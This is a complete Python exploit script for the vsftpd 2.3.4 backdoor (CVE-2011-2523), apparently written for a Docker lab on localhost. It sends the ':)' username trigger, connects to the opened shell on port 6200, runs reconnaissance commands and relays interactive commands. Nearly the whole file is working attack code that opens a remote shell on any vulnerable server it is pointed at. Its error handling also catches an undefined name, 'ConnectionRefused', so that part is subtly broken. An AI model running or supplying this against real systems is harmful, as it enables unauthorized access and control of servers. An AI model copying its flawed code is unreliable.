#!/usr/bin/env python3
"""
Metasploit-compatible exploitation of vsftpd 2.3.4
Works with the localhost port mapping setup
"""
import socket
import time
import sys
import threading
import subprocess

def exploit_vsftpd(ftp_host='localhost', ftp_port=2121, backdoor_port=6200):
    """
    Exploits vsftpd 2.3.4 backdoor in a Metasploit-compatible way
    """
    print("[*] vsftpd 2.3.4 Backdoor Exploit (Metasploit-compatible)")
    print(f"[*] Target: {ftp_host}:{ftp_port}")
    print(f"[*] Backdoor port: {backdoor_port}")
    print("-" * 50)
    
    try:
        # Step 1: Connect to FTP and trigger backdoor
        print(f"[*] Connecting to FTP service on {ftp_host}:{ftp_port}")
        ftp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        ftp.settimeout(10)
        ftp.connect((ftp_host, ftp_port))
        
        # Receive banner
        banner = ftp.recv(1024).decode('utf-8', errors='ignore')
        print(f"[+] Banner: {banner.strip()}")
        
        if '2.3.4' not in banner:
            print("[!] Warning: Target may not be vsftpd 2.3.4")
        
        # Send backdoor trigger (Metasploit uses a random username with :) suffix)
        print("[*] Sending backdoor trigger")
        trigger_user = "user" + ":)"  # Metasploit uses random string + :)
        ftp.send(f"USER {trigger_user}\r\n".encode())
        response = ftp.recv(1024).decode('utf-8', errors='ignore')
        
        if "331" in response:
            print("[+] USER accepted, sending PASS")
            ftp.send(b"PASS invalid\r\n")
            try:
                response = ftp.recv(1024).decode('utf-8', errors='ignore')
                print(f"[*] PASS response: {response.strip()}")
            except:
                pass
        
        ftp.close()
        
        # Step 2: Wait for backdoor to open
        print(f"[*] Waiting for backdoor to open on port {backdoor_port}...")
        time.sleep(2)
        
        # Step 3: Connect to backdoor
        print(f"[*] Attempting to connect to backdoor on {ftp_host}:{backdoor_port}")
        
        backdoor = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        backdoor.settimeout(10)
        backdoor.connect((ftp_host, backdoor_port))
        
        print("[+] Successfully connected to backdoor!")
        print("[*] Command shell session opened")
        print("-" * 50)
        print("[*] Type commands below (type 'exit' to quit)")
        print("-" * 50)
        
        # Create interactive shell
        def receive_output():
            while True:
                try:
                    data = backdoor.recv(4096)
                    if data:
                        print(data.decode('utf-8', errors='ignore'), end='')
                    else:
                        break
                except:
                    break
        
        # Start receiver thread
        recv_thread = threading.Thread(target=receive_output, daemon=True)
        recv_thread.start()
        
        # Send commands
        try:
            # Send initial commands to verify access
            backdoor.send(b"id\n")
            time.sleep(0.5)
            backdoor.send(b"whoami\n")
            time.sleep(0.5)
            backdoor.send(b"pwd\n")
            time.sleep(0.5)
            
            # Interactive loop
            while True:
                try:
                    cmd = input()
                    if cmd.lower() == 'exit':
                        break
                    backdoor.send((cmd + '\n').encode())
                except KeyboardInterrupt:
                    break
                except EOFError:
                    break
        except Exception as e:
            print(f"\n[-] Error in interactive session: {e}")
        
        backdoor.close()
        print("\n[*] Session closed")
        
    except socket.timeout:
        print(f"[-] Connection timeout - backdoor may not have opened on port {backdoor_port}")
        print("[!] This could mean:")
        print("    1. The target is not vulnerable")
        print("    2. The backdoor port is blocked")
        print("    3. The service crashed")
        
    except ConnectionRefused as e:
        print(f"[-] Connection refused on port {backdoor_port}")
        print("[!] The backdoor did not open. Target may not be vulnerable.")
        
    except Exception as e:
        print(f"[-] Exploitation failed: {e}")
        return False
    
    return True

def main():
    print("="*60)
    print("  vsftpd 2.3.4 Backdoor Exploit (CVE-2011-2523)")
    print("  Metasploit-Compatible Version for Docker Lab")
    print("="*60)
    
    # Default ports for the lab
    ftp_port = 2121
    backdoor_port = 6200
    
    # Check for command line arguments
    if len(sys.argv) > 1:
        ftp_port = int(sys.argv[1])
    if len(sys.argv) > 2:
        backdoor_port = int(sys.argv[2])
    
    print(f"\n[*] Using ports: FTP={ftp_port}, Backdoor={backdoor_port}")
    print("[*] (Change with: python {sys.argv[0]} <ftp_port> <backdoor_port>)\n")
    
    # Run exploit
    exploit_vsftpd('localhost', ftp_port, backdoor_port)

if __name__ == "__main__":
    main()
